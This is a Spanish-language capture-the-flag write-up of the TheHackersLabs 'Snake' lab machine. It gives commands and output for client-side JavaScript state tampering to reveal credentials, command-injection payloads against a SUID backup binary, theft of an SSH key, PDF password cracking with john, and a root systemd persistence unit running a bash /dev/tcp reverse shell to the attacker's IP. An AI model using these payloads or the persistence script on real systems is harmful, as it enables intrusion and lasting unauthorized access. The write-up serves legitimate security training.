---
title: "TheHackersLabs: Snake"
cover: "/images/writeups/Snake/cover.png"
date: 2027-01-01
draft: false
plataforma: "The Hackers Labs"
tags: ["ctf", "thehackerslabs", "javascript", "dom-manipulation", "suid", "command-injection", "pdf-cracking", "john-the-ripper", "reverse-shell", "systemd-persistence", "pivoting", "credential-reuse"]
categories: ["writeups"]
summary: "Recorrido completo de la máquina SNAKE de TheHackersLabs: manipulación del estado del juego JavaScript en el navegador para extraer credenciales, escalada de privilegios mediante binario SUID vulnerable a inyección de comandos, pivoting hacia el host real con clave SSH exfiltrada, cracking de PDF protegido con contraseña y persistencia mediante unidad systemd con reverse shell."
sistema: ["linux"]
dificultad: "principiante"
---

*Un recorrido completo de la máquina SNAKE, detallando la manipulación del estado de un juego web JavaScript mediante la consola del navegador para revelar credenciales codificadas, la escalada de privilegios en un contenedor mediante un binario SUID vulnerable a inyección de comandos, el movimiento lateral hacia el host real a través de una clave SSH exfiltrada, el descifrado de un PDF protegido con contraseña mediante fuerza bruta y la persistencia final mediante una unidad systemd que lanza una reverse shell con privilegios de root.*

**Publicado el 1 de enero de 2027 · Por Ne0t3k · 15 minutos de lectura**

La máquina SNAKE de TheHackersLabs plantea una cadena de ataque que arranca con la manipulación del DOM en el navegador — explotando un juego arcade cuyo estado se expone globalmente — y termina con control total de dos contextos: un contenedor de puntuaciones y el servidor host real. El punto de entrada es la inspección del código JavaScript del juego, que revela credenciales SSH codificadas en Base64. A partir de ahí, la escalada se produce mediante un binario SUID que concatena comandos sin sanitizar, permitiendo el acceso a `/root`. El movimiento lateral hacia el host real se consigue con una clave privada exfiltrada desde el contenedor, donde un PDF protegido con contraseña contiene las credenciales de administrador, lo que nos permite modificar la contraseña de root para elevar privilegios. La persistencia final se implementa mediante una unidad systemd que mantiene una reverse shell hacia el equipo atacante.

IP objetivo: `10.0.2.140`. IP atacante: `10.0.2.3`. Las flags se muestran parcialmente censuradas para no facilitar la resolución directa a terceros; el objetivo de este artículo es documentar la metodología, no las respuestas.

## Reconocimiento — Escaneo de puertos

Un escaneo de descubrimiento de hosts localiza el objetivo en la red local:

<pre class="term-log">
<span class="cmd">$ nmap -sP 10.0.2.0/24</span>
Starting Nmap 7.99 ( https://nmap.org ) at 2027-01-01 13:50 +0100
Nmap scan report for 10.0.2.140
Host is up (0.00047s latency).
MAC Address: 08:00:27:DA:1F:8C (Oracle VirtualBox virtual NIC)
Nmap done: 256 IP addresses (4 hosts up) scanned in 11.18 seconds
</pre>

**Desglose de parámetros:**

- `-sP`: escaneo de ping (skip port scan); envía paquetes ICMP echo request, TCP SYN al puerto 443 y TCP ACK al puerto 80 para determinar hosts activos.

El escaneo SYN con detección de versión confirma los servicios expuestos:

<pre class="term-log">
<span class="cmd">$ nmap -sSV -A -p- --open -n -Pn 10.0.2.140</span>
Starting Nmap 7.99 ( https://nmap.org ) at 2027-01-01 13:52 +0100
Nmap scan report for 10.0.2.140
Host is up (0.00093s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.6 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    nginx 1.28.3 (Ubuntu)
|_http-server-header: nginx/1.28.3 (Ubuntu)
|_http-title: SNAKE :: thl arcade
<span class="hl">2222/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)</span>
MAC Address: 08:00:27:DA:1F:8C (Oracle VirtualBox virtual NIC)
Aggressive OS guesses: Linux 4.15 - 5.19 (97%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop

Nmap done: 1 IP address (1 host up) scanned in 19.08 seconds
</pre>

**Desglose de parámetros:**

- `-sS`: escaneo SYN (semiabierto); confirma los puertos por respuesta syn-ack.
- `-sV`: detección de versión de servicio mediante fingerprinting.
- `-A`: modo agresivo; combina detección de SO, detección de versión, scripts NSE por defecto y traceroute.
- `-p-`: rango completo de puertos (1-65535).
- `--open`: muestra únicamente puertos en estado abierto.
- `-n`: desactiva la resolución DNS inversa.
- `-Pn`: omite la fase de descubrimiento de host, tratando el objetivo como activo.

El escaneo revela tres servicios relevantes: SSH estándar (22), HTTP (80) y un segundo SSH en el puerto 2222, este último correspondiente al contenedor de puntuaciones.

## Web — Manipulación del estado del juego

Se comienza examinando el contenido servido por nginx. La página principal muestra un juego arcade en el que el jugador debe alcanzar 1000 puntos para desbloquear el premio de temporada: los accesos al servidor de puntuaciones.

![Página Web](/images/writeups/Snake/01-Web.png)

<pre class="term-log">
<span class="cmd">$ curl -s http://10.0.2.140/</span>
...
&lt;p&gt;El primer jugador que llegue a &lt;strong&gt;1000 puntos&lt;/strong&gt; en una partida
   desbloquea el &lt;em&gt;premio de temporada&lt;/em&gt;: los accesos del servidor
   de puntuaciones.&lt;/p&gt;

&lt;div id="prize" class="prize locked"&gt;&amp;#128274; bloqueado&lt;/div&gt;
...
<span class="hl">&lt;script src="assets/game.js"&gt;&lt;/script&gt;</span>
</pre>

El HTML no contiene lógica de validación ni credenciales visibles, pero carga un script externo en la ruta `assets/game.js`. Este archivo es el que implementa la lógica del juego, por lo que se descarga para analizarlo estáticamente:

<pre class="term-log">
<span class="cmd">$ curl -i http://10.0.2.140/assets/game.js</span>
HTTP/1.1 200 OK
Server: nginx/1.28.3 (Ubuntu)
Content-Type: application/javascript
Content-Length: 5534

/* snake arcade - v1.4
 * premio de temporada protegido en cliente.
 */
(function () {
  "use strict";

  <span class="hl">var WIN_SCORE = 1000;</span>

  /* premio de temporada (codificado) */
  <span class="hl">var PRIZE_B64 = "AXEHegoIHxcTFXoeH3oOHxcKFQg...";</span>
  <span class="hl">var PRIZE_K = 0x5a;</span>

  var state = {
    <span class="hl">score: 0,</span>
    best: parseInt(localStorage.getItem("snake.best") || "0", 10),
    playing: false,
    over: false,
    won: false,
    tick: 0,
    speed: 140
  };

  function checkWin() {
    if (state.won) return;
    <span class="hl">if (state.score &lt; WIN_SCORE) return;</span>
    state.won = true;
    state.playing = false;
    <span class="hl">reveal();</span>
  }

  function reveal() {
    <span class="hl">var raw = atob(PRIZE_B64);</span>
    var out = "";
    for (var i = 0; i &lt; raw.length; i++) {
      out += String.fromCharCode(raw.charCodeAt(i) ^ PRIZE_K);
    }
    prizeEl.classList.remove("locked");
    prizeEl.classList.add("unlocked");
    <span class="hl">prizeEl.textContent = out;</span>
  }

  function loop(ts) {
    if (state.playing && ts - state.tick > state.speed) {
      state.tick = ts;
      step();
    }
    <span class="hl">checkWin();</span>
    draw();
    <span class="hl">requestAnimationFrame(loop);</span>
  }

  /* estado publico del juego (para integraciones y depuracion) */
  <span class="hl">window.SNAKE = state;</span>
  window.requestAnimationFrame(loop);
})();
</pre>

### Análisis del código

El script declara tres piezas fundamentales:

- `WIN_SCORE`: puntuación necesaria para ganar, fijada en 1000 puntos.
- `PRIZE_B64`: premio codificado en Base64.
- `PRIZE_K`: clave XOR estática con el valor hexadecimal `0x5a`.

El objeto `state` contiene el estado completo de la partida, incluyendo `score`, `playing`, `over` y `won`.

La función `step()` aumenta `state.score` cada vez que la serpiente come:

```javascript
state.score += 1;
```

Después ejecuta `checkWin()`. Además, el bucle principal `loop()` se ejecuta continuamente mediante `requestAnimationFrame()` y vuelve a llamar a `checkWin()` en cada fotograma. Como consecuencia, no es necesario comer un último objeto para activar la comprobación: basta con que `score` alcance el valor esperado antes del siguiente ciclo de ejecución.

Cuando `state.score` es mayor o igual que `WIN_SCORE`, ocurre lo siguiente:

1. `checkWin()` marca `state.won = true`.
2. Detiene la partida con `state.playing = false`.
3. Invoca la función `reveal()`.
4. `reveal()` decodifica `PRIZE_B64` con `atob()`.
5. Aplica XOR a cada byte resultante usando `PRIZE_K`.
6. Inserta el texto resultante en el elemento `prizeEl`, desbloqueando visualmente el premio.

### Exposición del objeto de estado

Aunque el juego está encapsulado dentro de una función anónima autoejecutable, al final expone el estado interno mediante:

```javascript
window.SNAKE = state;
```

En JavaScript, `window` es el objeto global del navegador. Esta asignación no crea una copia de `state`; expone una **referencia** al mismo objeto. Por tanto, si se modifica `window.SNAKE.score`, también se modifica la variable interna `state.score` utilizada por `checkWin()`.

Esto convierte una protección aparentemente local en un fallo explotable:

- La puntuación se valida únicamente en el navegador.
- El premio está embebido en el propio JavaScript.
- El estado del juego se expone globalmente.
- No existe ninguna validación adicional por parte del servidor.

**Explotación desde la consola del navegador:**

1. Abrir `http://10.0.2.140/` en el navegador.
2. Abrir las herramientas de desarrollo (`F12`) y acceder a la pestaña **Consola**.
3. Ejecutar: `window.SNAKE.score = 1000;`

No es necesario ejecutar `checkWin()` ni `reveal()` manualmente. Ambas funciones están dentro del cierre de la función anónima y no son globales, pero el bucle del juego invoca `checkWin()` automáticamente en el siguiente fotograma.

En cuanto se procesa el siguiente ciclo de `requestAnimationFrame()`, la comprobación resulta afirmativa y el premio se desbloquea:

![Página Web](/images/writeups/Snake/02-Web.png)

<pre class="term-log">
<span class="hl-green">[+] PREMIO DE TEMPORADA DESBLOQUEADO
    -------------------------0]--------
    usuario  : nohh022
    password : js...

    ssh nohh022@10.0.2.140 -p 2222
    (o tambien: ssh nohh022@snake.thl -p 2222)

    Servidor de puntuaciones del arcade. No lo compartas.</span>
</pre>

## Acceso inicial — SSH al contenedor (puerto 2222)

Se establece conexión con el servicio SSH interno:

<pre class="term-log">
<span class="cmd">$ ssh nohh022@10.0.2.140 -p 2222</span>
nohh022@10.0.2.140's password: 
Welcome to Ubuntu 24.04.5 LTS (GNU/Linux 7.0.0-38-generic x86_64)
...
nohh022@snake-jail:~$ id && hostname
uid=1001(nohh022) gid=1001(nohh022) groups=1001(nohh022)
snake-jail
nohh022@snake-jail:~$ cat user.txt
<span class="hl-green">THL{7k...}</span>
nohh022@snake-jail:~$ cat notas.txt
notas de mantenimiento - nohh022
...
[ ] revisar snakectl con el equipo de seguridad
    Me dicen que el binario de backups (/usr/local/bin/snakectl) sigue
    sin parchear. Tiene la CVE-2026-123158: al parecer se puede colar
    cualquier comando a traves del parametro del directorio y el binario
    corre como root (SUID)...
    Y ojo: el sobre de recuperacion del servidor REAL (el de fuera del
    contenedor) vive en /root de esta maquina...
</pre>

La flag de usuario se obtiene inmediatamente. Las notas revelan el vector de escalada: `/usr/local/bin/snakectl` es un binario SUID root vulnerable a inyección de comandos en el parámetro del directorio.

## Escalada de privilegios — Binario SUID vulnerable

Se inspecciona el binario y se confirma su configuración:

<pre class="term-log">
<span class="cmd">nohh022@snake-jail:~$ ls -l /usr/local/bin/snakectl</span>
-rwsr-xr-x 1 root root 16368 Nov 10 13:34 /usr/local/bin/snakectl
<span class="cmd">nohh022@snake-jail:~$ /usr/local/bin/snakectl --help</span>
snakectl 1.4 - gestor de backups
uso: snakectl backup <directorio>
</pre>

El bit SUID (`-rwsr-xr-x`) permite la ejecución con privilegios de root. La inyección de comandos se confirma mediante el separador `;` y el comentario `#`:

<pre class="term-log">
<span class="cmd">nohh022@snake-jail:~$ /usr/local/bin/snakectl backup '/tmp; id; #'</span>
tar: Removing leading `/' from member names
<span class="hl">uid=0(root) gid=0(root) groups=0(root),1001(nohh022)</span>
[+] backup completado en /var/backups/
</pre>

Con privilegios de root, se localiza el material para escapar del contenedor:

<pre class="term-log">
<span class="cmd">nohh022@snake-jail:~$ /usr/local/bin/snakectl backup '/tmp; ls -la /root; #'</span>
...
drwx------ 1 root root 4096 Nov 10 13:32 .ssh_backup
-rw------- 1 root root  549 Nov 10 13:33 dherediat_id_rsa.b64

<span class="cmd">nohh022@snake-jail:~$ /usr/local/bin/snakectl backup '/tmp; cat /root/LEEME.txt; #'</span>
...
Cuenta de servicio del arcade (base64):
bm9oaDAyMjpqc2M5bzc5OFFvUVY=
...
</pre>

Se exfiltra la clave SSH privada codificada en Base64:

<pre class="term-log">
<span class="cmd">nohh022@snake-jail:~$ /usr/local/bin/snakectl backup '/tmp; cp /root/.ssh_backup/dherediat_id_rsa.b64 /home/nohh022/; chown nohh022:nohh022 /home/nohh022/dherediat_id_rsa.b64; chmod 600 /home/nohh022/dherediat_id_rsa.b64; #'</span>
</pre>

## Movimiento lateral — Acceso al host real

Desde el equipo atacante, se descarga y decodifica la clave:

<pre class="term-log">
<span class="cmd">$ scp -P 2222 nohh022@10.0.2.140:/home/nohh022/dherediat_id_rsa.b64 .</span>
<span class="cmd">$ base64 -d dherediat_id_rsa.b64 > dherediat_id_rsa</span>
<span class="cmd">$ chmod 600 dherediat_id_rsa</span>
<span class="cmd">$ ssh -i dherediat_id_rsa -p 22 dherediat@10.0.2.140</span>
Welcome to Ubuntu 26.04.1 LTS (GNU/Linux 7.0.0-38-generic x86_64)
...
dherediat@SNAKE:~$ id && hostname
uid=1001(dherediat) gid=1001(dherediat) groups=1001(dherediat)
SNAKE
</pre>

Se ha accedido al host real (`SNAKE`) como usuario `dherediat`.

## Descifrado de PDF — Credenciales de administrador

En el directorio personal se localiza un PDF protegido:

<pre class="term-log">
<span class="cmd">dherediat@SNAKE:~$ ls -la</span>
-rw-r--r-- 1 dherediat dherediat 37249 Nov 10 14:55 pisha.pdf
</pre>

Se descarga y se intenta extraer su contenido:

<pre class="term-log">
<span class="cmd">$ scp -i dherediat_id_rsa -P 22 dherediat@10.0.2.140:/home/dherediat/pisha.pdf .</span>
<span class="cmd">$ pdfinfo pisha.pdf</span>
Command Line Error: Incorrect password
</pre>

Se utiliza `pdf2john` para extraer el hash de la contraseña y `john` con la wordlist `rockyou.txt` para crackearlo:

<pre class="term-log">
<span class="cmd">$ pdf2john pisha.pdf > pisha.hash</span>
<span class="cmd">$ john --wordlist=/usr/share/wordlists/rockyou.txt pisha.hash</span>
Using default input encoding: UTF-8
Loaded 1 password hash (PDF [MD5 SHA2 RC4/AES 32/64])
<span class="hl">sn...         (pisha.pdf)</span>
...
<span class="cmd">$ pdftotext -upw 'sn...' pisha.pdf pisha.txt && cat pisha.txt</span>
<span class="hl">dherediat:Sn...</span>
</pre>

## Enumeración interna — Servicio GCC y túnel SSH

Se descubre un servicio interno escuchando únicamente en loopback:

<pre class="term-log">
<span class="cmd">dherediat@SNAKE:~$ ss -lnt</span>
State    Recv-Q   Send-Q   Local Address:Port      Peer Address:Port
LISTEN   0        5        127.0.0.1:8080          0.0.0.0:*
...
</pre>

Se establece un túnel SSH reverso desde SNAKE hacia Kali para acceder al servicio:

<pre class="term-log">
<span class="cmd">dherediat@SNAKE:~$ ssh -N -o ExitOnForwardFailure=yes -R 127.0.0.1:18080:127.0.0.1:8080 kali@10.0.2.3</span>

# En otra terminal de Kali:
<span class="cmd">$ ss -lnt | grep ':18080'</span>
LISTEN 0 128 127.0.0.1:18080 0.0.0.0:*
</pre>

**Desglose de parámetros:**

- `-N`: no ejecuta comando remoto; solo establece el reenvío.
- `-o ExitOnForwardFailure=yes`: termina si no puede abrir el puerto remoto.
- `-R 127.0.0.1:18080:127.0.0.1:8080`: túnel inverso; Kali escucha en su puerto 18080 y las peticiones se redirigen al puerto 8080 de SNAKE.

![Página Web](/images/writeups/Snake/03-Web-tunel.png)

## Escalada final — Modificación de credenciales

Las credenciales modificadas en el servicio GCC permiten escalar a root mediante `su`:

![Página Web](/images/writeups/Snake/04-Modificar-Pass.png)

![Página Web](/images/writeups/Snake/05-Pass-Modificada.png)

<pre class="term-log">
<span class="cmd">dherediat@SNAKE:~$ su -</span>
Password: 
root@SNAKE:~# id && hostname
uid=0(root) gid=0(root) groups=0(root)
SNAKE
root@SNAKE:~# cat /root/root.txt
<span class="hl-green">THL{zN...}</span>
</pre>

## Persistencia — Reverse shell con systemd

Para mantener el acceso root persistente, se crea un script de reverse shell y una unidad systemd:

**Script `/usr/local/bin/snake-writeup-reverse.sh`:**

```bash
#!/bin/bash
KALI_IP="10.0.2.3"
KALI_PORT="4444"

while true; do
    /bin/bash -i >& /dev/tcp/${KALI_IP}/${KALI_PORT} 0>&1
    /usr/bin/sleep 15
done
```

**Unidad `/etc/systemd/system/snake-writeup.service`:**

```ini
[Unit]
Description=SNAKE writeup reverse shell - laboratorio
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=root
Group=root
ExecStart=/usr/local/bin/snake-writeup-reverse.sh
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
```

**Activación:**

<pre class="term-log">
<span class="cmd">root@SNAKE:~# chmod 700 /usr/local/bin/snake-writeup-reverse.sh</span>
<span class="cmd">root@SNAKE:~# systemctl daemon-reload</span>
<span class="cmd">root@SNAKE:~# systemctl enable --now snake-writeup.service</span>
</pre>

**Recepción en Kali:**

<pre class="term-log">
<span class="cmd">$ nc -nlvp 4444</span>
listening on [any] 4444 ...
connect to [10.0.2.3] from (UNKNOWN) [10.0.2.140] 59742
bash: cannot set terminal process group (3184): Inappropriate ioctl for device
bash: no job control in this shell
root@SNAKE:/# id && hostname
uid=0(root) gid=0(root) groups=0(root)
SNAKE
</pre>

La conexión persiste automáticamente incluso si se cierra o reinicia la máquina objetivo, gracias a la configuración `Restart=always` y `WantedBy=multi-user.target`.

![Página Web](/images/writeups/Snake/06-Persistencia.png)

## Conclusión

La cadena de compromiso de SNAKE ilustra la importancia de la seguridad en el cliente: la exposición del estado del juego mediante `window.SNAKE` permitió la extracción de credenciales sin necesidad de vulnerar el servidor web directamente. La escalada en el contenedor explotó un binario SUID mal sanitizado que permitió la ejecución de comandos arbitrarios como root. El movimiento lateral se consiguió mediante una clave SSH almacenada inseguramente, y la escalada final en el host se produjo por reutilización de credenciales entre contextos (PDF y sistema de gestión de credenciales) para la posterior modificaciónde credenciales de root. La persistencia mediante systemd demuestra cómo un atacante puede mantener acceso permanente una vez comprometido el sistema.

**Medidas correctivas:** validar la entrada en binarios SUID (usando arrays en lugar de concatenación de strings), nunca almacenar claves SSH sin cifrar en contenedores, evitar la reutilización de contraseñas entre servicios y contextos, y monitorizar la creación de unidades systemd no autorizadas.

## Certificado de máquina completada

![Certificado de finalización — Snake (The Hackers Labs)](/images/writeups/Snake/certificado-neotek-snake.png)
